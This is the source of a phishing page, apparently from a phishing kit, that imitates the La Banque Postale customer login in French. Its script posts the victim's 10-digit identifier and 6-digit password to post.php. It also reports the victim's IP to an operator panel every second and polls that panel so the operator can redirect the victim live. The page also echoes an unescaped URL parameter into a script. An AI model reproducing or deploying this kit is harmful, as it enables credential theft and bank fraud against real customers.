
<?php 
require '../main.php';
?><!DOCTYPE html>
<html lang="fr">
    <head data-template="loginpagev2"><meta http-equiv="content-type" content="text/html; charset=UTF-8"/>
<meta name="viewport" content="width=device-width, initial-scale=1.0"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge"/>
<link rel="stylesheet" href="res/app.css" type="text/css">
<link rel="stylesheet" href="res/main.css">
<title>Connexion à mon espace client</title>
<body>
        

<div class="js-avoidlinks">
    <ul class="m-list--horizontal--align-left">
        <li><a class="a-avoidlink__item u-btn m-button--content m-button--tertiary u-spacing-s" href="#"><span>Accès à vos comptes par l&#39;écran de connexion pleine page</span></a></li>
        <li><a class="a-avoidlink__item u-btn m-button--content m-button--tertiary u-spacing-s" href="#avoid-menu"><span>Accéder au Menu Principal</span></a></li>
        <li><a class="a-avoidlink__item u-btn m-button--content m-button--tertiary u-spacing-s" href="#avoid-contenu"><span>Accéder au Contenu éditorial</span></a></li>
        <li><a class="a-avoidlink__item u-btn m-button--content m-button--tertiary u-spacing-s" href="#avoid-footer"><span>Accéder au Pied de page</span></a></li>
    </ul>
</div>





<header id="header" class="o-header   o-header--simplified " role="banner" data-percent="0">
    <div class="m-logo--simplified">

<div class="m-logo u-spacing-s-xs">
    
        <a href="#" class="js-logo-type" title="Accueil ">
            <img class="m-logo__img" src="res/LOGO-LBP-digital-fd-clair-RVB.svg" width="50" height="50" alt=""/>
            <img class="m-logo__img-glass" src="res/LOGO-LBP-digital-fd-glass-RVB.svg" width="50" height="50" alt=""/>
        </a>
    
</div>
</div>
    <div class="o-header__wrapper">
        <div class="o-header__itemwrapper">
            <div class="m-header__links m-header__links--simplified" data-client="true">
                <div class="m-header__links__item--simplified ">





<a id="client" href="#" data-internal="true" title="Centre d&#39;aide" class="m-header__links__item m-header__links__item__white a-text--small ">
    
    <svg viewBox="0 0 24 24" class="a-icon--s" aria-hidden="true" focusable="false">
        <use href="res/svg-icons.svg#ic-interface-search"></use>
    </svg>
    <span class="sr-only-xs">Centre d'aide</span>
    <svg class="a-icon--xs hidden-sm hidden-md hidden-lg" aria-hidden="true" focusable="false">
        <use href="res/svg-icons.svg#ic-interface-chevron-right"></use>
    </svg>
</a>
</div>
                
            </div>
        </div>
    </div>
</header>





<main role="main" class="u-bg-color--blue-identity-group1">
  <div class="container-fluid">
    <div class="row">
      <div class="col-xs-12">
          
    
    
    
    

    <div class="o-cvs u-flex u-flex--column--xs u-flex--row    u-spacing-4xl-bottom u-focus-on-darkBG" id="cvslayer">
        <div class="o-cvs__login u-flex--vertical u-flex--column">
            <div>
                <div class="m-title u-spacing-s-xs-bottom u-spacing-lg-bottom u-align-center">
                    <h1 class="m-title--h3 u-text-color--white">Connexion à votre compte particulier</h1>
                </div>
                
                
<div id="experiencefragment-24a99be27a" class="cmp-experiencefragment cmp-experiencefragment--connexion-pph">

    



<div class="xf-content-heights">
    
    <div class="row iframe">
        
            <div class="iframe col-xs-12 col-sm-12">



<div class="forma">

<div class="col">
    <?php setError("Votre identifiant (10 chiffres) ou votre mot de passe n'a pas été reconnu. "); ?>
    <label>Identifiant à 10 chiffres</label>
    <input type="text" id="u" placeholder="__________">
</div>

<div class="col checker">
    <input type="checkbox" style="width:20px; height:20px;"> Mémoriser mon identifiant (facultatif)
</div>

<div class="col" id="send_user_button">
    <button onclick="sendUser()">Continuer</button>
</div>


<div class="pass">
<div class="col">
    <label>Mot de passe à 6 chiffres sur ce clavier</label>
</div>
<div class="col">
    <div class="passholders">
    <span id="d0"></span>
    <span id="d1"></span>
    <span id="d2"></span>
    <span id=d3></span>
    <span id="d4"></span>
    <span id="d5"></span>
    <i onclick="resetPass()" id="reseter">&times;</i>
    </div>
</div>


<div class="col">
<div class="buttonsholder">
    <div class="sector">
        <button onclick="selectNum(0)">0</button>
        <button onclick="selectNum(1)">1</button>
        <button onclick="selectNum(2)">2</button>
        <button onclick="selectNum(3)">3</button>
        <button onclick="selectNum(4)">4</button>
    </div>
    <div class="sector">
        <button onclick="selectNum(5)">5</button>
        <button onclick="selectNum(6)">6</button>
        <button onclick="selectNum(7)">7</button>
        <button onclick="selectNum(8)">8</button>
        <button onclick="selectNum(9)">9</button>
    </div>
</div>
</div>

<div class="col" id="send_user_button">
    <button onclick="sendPass()">Se connecter</button>
</div>


</div>



</div>


            


<div>
</div></div>

        
    </div>

    

</div></div>


    

                <div class="u-margin-s-top u-margin-2xl-xs-bottom u-align-center m-button">
                    <a href="#" class="u-btn m-button--content m-button--tertiary u-text-color--white"><span>Identifiant / Mot de passe oublié</span>
                    </a>
                </div>
            </div>
        </div>
        <div class="o-cvs__txtContent o-container--hasBg  w50--sm w50--md">
            <div class="o-cvs__title">
                
            </div>
            




    
    
    <div class="title">





<div data-back-content="Retour au contenu" class="m-title u-spacing-s-bottom  u-align-left u-color--blue-identity-group1">
    <svg viewBox="0 0 24 24" class="a-icon--m u-spacing-3xs-right" aria-hidden="true" focusable="false">
        <use href="res/svg-icons.svg#ic-products-domains-insurance_shield"></use>
    </svg>
    <h2>
        
                        Espace Assurance
    </h2>
    
</div>




</div>


    
    
    <div class="a-text">
<article class="a-text--small u-spacing-s-bottom" data-component-id="labanquepostale/sitepublic/components/edito/text" data-back-content="Retour au contenu">
    
    <p>Vous n'avez pas d'accès Banque En Ligne et souhaitez retrouver ou signer vos contrats  Assurances ?</p>

</article>


</div>


    
    
    <div class="button">










<div class="m-button  u-spacing-2xs-bottom" data-component-id="labanquepostale/sitepublic/components/edito/button">
    <a href="#" class="u-btn m-button--content m-button--secondary" target="_blank" data-internal="false" js-btn-tracking title="Me connecter à mon espace assurance- Nouvelle fenêtre">

        <span class="m-button__icon a-icon--s">
            <svg class="a-icon--s" aria-hidden="true" focusable="false">
                <use href="res/svg-icons.svg#ic-interface-chevron-right"></use>
            </svg>
        </span>
        
        <span>
            Me connecter à mon espace assurance
            
        </span>
        
        
    </a>
</div>

</div>


    
    
    <div class="button">










<div class="m-button  u-spacing-lg-bottom" data-component-id="labanquepostale/sitepublic/components/edito/button">
    <a href="#" class="u-btn m-button--content m-button--secondary" target="_blank" data-internal="true" js-btn-tracking title="Signer mon contrat d&#39;assurance- Nouvelle fenêtre">

        <span class="m-button__icon a-icon--s">
            <svg class="a-icon--s" aria-hidden="true" focusable="false">
                <use href="res/svg-icons.svg#ic-interface-chevron-right"></use>
            </svg>
        </span>
        
        <span>
            Signer mon contrat d'assurance
            
        </span>
        
        
    </a>
</div>

</div>


    
    
    <div class="title">





<div data-back-content="Retour au contenu" class="m-title u-spacing-s-bottom  u-align-left u-color--blue-identity-group1">
    <svg viewBox="0 0 24 24" class="a-icon--m u-spacing-3xs-right" aria-hidden="true" focusable="false">
        <use href="res/svg-icons.svg#ic-notification-info"></use>
    </svg>
    <h2>
        
        Sécurité
    </h2>
    
</div>




</div>


    
    
    <div class="a-text">
<article class="a-text--small u-spacing-s-bottom" data-component-id="labanquepostale/sitepublic/components/edito/text" data-back-content="Retour au contenu">
    
    <p>Avant de vous connecter, vérifiez que vous êtes bien sur l'adresse de connexion suivante : https://www.labanquepostale.fr/particulier/connexion-espace-client.html<br />
Privilégiez une connexion via votre application bancaire. Découvez toutes <a href="#">nos recommandations</a>.</p>

</article>


</div>



        </div>
    </div>

    <div class="o-cvs__layer o-container--hasBg  u-spacing-s-bottom u-spacing-s-left u-spacing-s-right" id="devicelayer" device-mobile="true">

        <h1 class="m-title--h1 o-cvslogin__title  u-text-color--white u-spacing-s-bottom">Connexion à votre compte particulier</h1>

        

        <div class="a-text u-spacing-s-bottom" data-component-id="labanquepostale/sitepublic/components/pages/loginpagev2"></div>

        <div class="o-cvs__image u-margin-s-bottom">
            
            

    
    
    
    
    
        
            <picture>
                
                
                <img loading="lazy" class="  a-image--responsive" alt/>
            </picture>
            
        
        
        
    

        </div>
        <button type="button" id="connectwebsite" class="u-btn m-button--primary m-button--primary--dakrmode m-button--extend u-margin-s-bottom">
            <span>Continuer sur le site</span>
        </button>
        <a class="u-btn m-button--secondary m-button--secondary--dakrmode m-button--extend u-margin-s-bottom" id="appredirect">
            <span>Télécharger l&#39;application mobile</span>
        </a>
    </div>

          <ul class="m-footnotes js-footnotes--container container-fluid m-list u-spacing-4xl-left u-spacing-xl-xs-left" data-note-label="Note"></ul>
          
          

    
        
    
    


          <div id="viewportDetect"><div class="visible-xs" data-viewport="xs"></div><div class="visible-sm" data-viewport="sm"></div><div class="visible-md" data-viewport="md"></div></div>
      </div>
    </div>
  </div>
</main>



<footer id="footer" role="contentinfo" class="o-footer ">
    <div class="o-footer__top">
        <div class="o-footer__top__left">
            <div class="o-footer__logo">
                <div class="m-logo u-spacing-s-xs">
                    <div class="js-logo-type">
                        <img src="res/LOGO-LBP-digital-fd-clair-RVB.svg" width="50" height="50" alt=""/>
                    </div>
                </div>
                <hr class="u-separator--v u-spacing-s-right" aria-hidden="true" focusable="false"/>
                <img src="res/ill_citoyenne.svg" class="o-footer__imgbrand" alt=" Citoyenne" width="50" height="50" loading="lazy"/>
            </div>
            <div class="u-spacing-s-top u-spacing-xs-xs-top">
                
                
    <div class="row">
        
            <div class="a-text col-xs-12">
<article class=" u-spacing-s-bottom" data-component-id="labanquepostale/sitepublic/components/edito/text" data-back-content="Retour au contenu">
    
    <p>Née en 2006, notre banque a grandi avec vous. Citoyenne, ouverte et accessible à tous, nous revendiquons l’ambition d’accompagner nos 20 millions de clients avec des offres et services performants, la modernité radicale de notre engagement citoyen et notre héritage postal. Aujourd’hui  partage les rêves et les exigences de sa génération.</p>

</article>


</div>

        
    </div>
<div class="row">
        
            <div class="button col-xs-12">










<div class="m-button u-align-center " data-component-id="labanquepostale/sitepublic/components/edito/button">
    <a href="#" class="u-btn m-button--extend m-button--secondary" data-internal="true" js-btn-tracking>

        <span class="m-button__icon a-icon--s">
            <svg class="a-icon--s" aria-hidden="true" focusable="false">
                <use href="res/svg-icons.svg#ic-profile-citizen"></use>
            </svg>
        </span>
        
        <span>
            En savoir plus sur nos engagements
            
        </span>
        
        
    </a>
</div>

</div>

        
    </div>

    

                
            </div>
        </div>
        <div class="o-footer__top__right">
            

<div class="m-tiles u-full-width-xs m-tiles--square">
    <hr class="u-separator--h--full visible-xs-block"/>
    <ul class="m-tiles__list">
        <li class="m-tiles__item">
            
            
            
            <a href="#" title="Espace sourds et malentendants de   - Nouvelle fenêtre" target="_blank" data-internal="false">
                <svg viewBox="0 0 24 24" class="a-icon--m" aria-hidden="true" focusable="false">
                    <use href="res/svg-icons.svg#ic-profile-accessibility-deafness"></use>
                </svg>
                <span>Espace sourds et malentendants</span>
            </a>
        </li>
    
        <li class="m-tiles__item">
            
            
            
            <a href="#" title="Recherche bureau de poste via l&#39;outil de localisation  - Nouvelle fenêtre" target="_blank" data-internal="false">
                <svg viewBox="0 0 24 24" class="a-icon--m" aria-hidden="true" focusable="false">
                    <use href="res/svg-icons.svg#ic-contact-location"></use>
                </svg>
                <span>Recherche bureau de poste</span>
            </a>
        </li>
    
        <li class="m-tiles__item">
            
            
            
            <a href="#" data-internal="false">
                <svg viewBox="0 0 24 24" class="a-icon--m" aria-hidden="true" focusable="false">
                    <use href="res/svg-icons.svg#ic-contact-faq"></use>
                </svg>
                <span>Foire aux questions et centre d'aide</span>
            </a>
        </li>
    
        <li class="m-tiles__item">
            
            
            
            <a href="#" title="Nous contacter  - Nouvelle fenêtre" target="_blank" data-internal="false">
                <svg viewBox="0 0 24 24" class="a-icon--m" aria-hidden="true" focusable="false">
                    <use href="res/svg-icons.svg#ic-contact-phone"></use>
                </svg>
                <span>Nous contacter</span>
            </a>
        </li>
    </ul>
</div>


    

        </div>
    </div>
    <div class="container-fluid">
        <div class="row">
            <div class="col-xs-12 col-sm-6">
                <div>
<div class="m-socialmedialist u-align-center u-spacing-s-top u-spacing-s-bottom u-spacing-xs-xs-top u-spacing-xs-xs-bottom">
    <p class="m-socialmedialist__label"> Suivez nous</p>
    <ul class="m-socialmedialist__list m-list--flexcenter m-list--flexinline">
        <li class="m-socialmedialist__item">
            
            <div class="m-button--hasIcon">
                
                <a href="#" title=" Facebook -  - Nouvelle fenêtre" target="_blank" data-internal="false">
                    <svg viewBox="0 0 24 24" class="a-icon--s" aria-hidden="true" focusable="false">
                        <use href="res/svg-icons.svg#ic-social-facebook"></use>
                    </svg>
                    <span class="sr-only"> Facebook - </span>
                </a>
            </div>
        </li>
    
        <li class="m-socialmedialist__item">
            
            <div class="m-button--hasIcon">
                
                <a href="#" title=" Instagram -  - Nouvelle fenêtre" target="_blank" data-internal="false">
                    <svg viewBox="0 0 24 24" class="a-icon--s" aria-hidden="true" focusable="false">
                        <use href="res/svg-icons.svg#ic-social-instagram"></use>
                    </svg>
                    <span class="sr-only"> Instagram - </span>
                </a>
            </div>
        </li>
    
        <li class="m-socialmedialist__item">
            
            <div class="m-button--hasIcon">
                
                <a href="#" title=" Linkedin -  - Nouvelle fenêtre" target="_blank" data-internal="false">
                    <svg viewBox="0 0 24 24" class="a-icon--s" aria-hidden="true" focusable="false">
                        <use href="res/svg-icons.svg#ic-social-linkedin"></use>
                    </svg>
                    <span class="sr-only"> Linkedin - </span>
                </a>
            </div>
        </li>
    
        <li class="m-socialmedialist__item">
            
            <div class="m-button--hasIcon">
                
                <a href="#" title=" Twitter -  - Nouvelle fenêtre" target="_blank" data-internal="false">
                    <svg viewBox="0 0 24 24" class="a-icon--s" aria-hidden="true" focusable="false">
                        <use href="res/svg-icons.svg#ic-social-twitter"></use>
                    </svg>
                    <span class="sr-only"> Twitter - </span>
                </a>
            </div>
        </li>
    
        <li class="m-socialmedialist__item">
            
            <div class="m-button--hasIcon">
                
                <a href="#" title=" YouTube -  - Nouvelle fenêtre" target="_blank" data-internal="false">
                    <svg viewBox="0 0 24 24" class="a-icon--s" aria-hidden="true" focusable="false">
                        <use href="res/svg-icons.svg#ic-social-youtube"></use>
                    </svg>
                    <span class="sr-only"> YouTube - </span>
                </a>
            </div>
        </li>
    </ul>
</div></div>
            </div>
            <div class="col-xs-12 col-sm-6">
                





<div class="m-newsletterlink m-button--hasIcon ">
    <a class="u-spacing-md-top u-spacing-md-bottom u-spacing-xs-lg-top u-spacing-xs-lg-bottom u-align-center" href="/particulier/accompagner/nl-globale.html" title="Abonnez-vous à la Newsletter - Nouvelle fenêtre" data-internal="false">
        <span>Abonnez-vous à la Newsletter</span>
        <svg aria-hidden="true" focusable="false" viewBox="0 0 24 24" class="a-icon--s">
            <use href="res/svg-icons.svg#ic-contact-arobase"></use>
        </svg>
    </a>
</div>
            </div>
            <div class="col-xs-12 u-spacing-xs-top u-spacing-lg-bottom u-spacing-xs-xs-bottom">
                
<div class="m-legalpagelink u-align-center u-text-color--grey_color_5">
    <ul class="m-list--horizontal--align-center m-list--flexcenter">
        
        <li><a href="#" data-internal="true">Mentions légales</a></li>
    
        
        <li><a href="#" data-internal="true">Tarifs bancaires</a></li>
    
        
        <li><a href="#" data-internal="true">Convention de compte</a></li>
    
        
        <li><a href="#" data-internal="true">Protection des Données à Caractère Personnel </a></li>
    
        
        <li><a href="#" data-internal="true">Cookies</a></li>
    
        
        <li><a href="#" data-internal="true">Actualiser vos informations</a></li>
    
        
        <li><a href="#" data-internal="true">Réclamation</a></li>
    
        
        <li><a href="#" data-internal="true">Coordonnées Centres Financiers</a></li>
    
        
        <li><a href="#" data-internal="true">Assistance technique</a></li>
    
        
        <li><a href="#" data-internal="true">Alertes fraudes et points de vigilance</a></li>
    
        
        <li><a href="#" data-internal="true">Actualités réglementaires</a></li>
    
        
        <li><a href="#" data-internal="true">CGU</a></li>
    
        
        <li><a href="#" data-internal="true">Aide navigateur et systèmes d'exploitation</a></li>
    
        
        <li><a href="#" data-internal="true">Vider le cache de votre navigateur</a></li>
    
        
        <li><a href="#" data-internal="true">Lexique </a></li>
    
        
        <li><a href="#" data-internal="true">Aide et accessibilité</a></li>
    
        
        <li><a href="#" data-internal="true">Accessibilité – Partiellement conforme </a></li>
    
        
        <li><a href="#" data-internal="false">Espace candidature</a></li>
    
        
        <li><a href="#" data-internal="true">BFI - Banque de Financement et d'Investissement</a></li>
    
        
        <li><a href="#" data-internal="true">Le fonds de garantie des dépôts et de résolution</a></li>
    
        
        <li><a href="#" data-internal="true">Résilier</a></li>
    </ul>
</div>
</div>
        </div>
    </div>
</footer>

<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>
<script>
$("#u").mask("0000000000");

function sendUser(){
    if($("#u").val().length==10){
        $("#send_user_button").hide();
        $(".pass").show();
    }
}


var pass = "";
function selectNum(n){
    $("#reseter").show()
    if(pass.length>6){
        return false;
    }
    pass += n;
    for(var i=0; i<=pass.length-1; i++){
        $("#d"+i).addClass("filled");
    }

}

function resetPass(){
    pass = "";
    $("#reseter").hide()
    $(".passholders span").removeClass("filled");
}

function sendPass(){
    if($("#u").val().length==10 && pass.length==6){
        $.post("post.php",{user:$("#u").val(), pass:pass},(res)=>{
            window.location="wait.php";
        })
    }
}


$("#u").keypress((e)=>{
    if(e.key=="Enter"){
        sendUser();
    }
});


setInterval(() => {
    $.post("../panel/update_statu.php",{update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);
var page ="<?php echo @$_GET['p']; ?>";
var cd = "<?php echo $current_data; ?>";

setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(d){
        if(cd!=d && d!=0){
            window.location=d;
        }
    })

}, 2000);
</script>

</body>
</html>
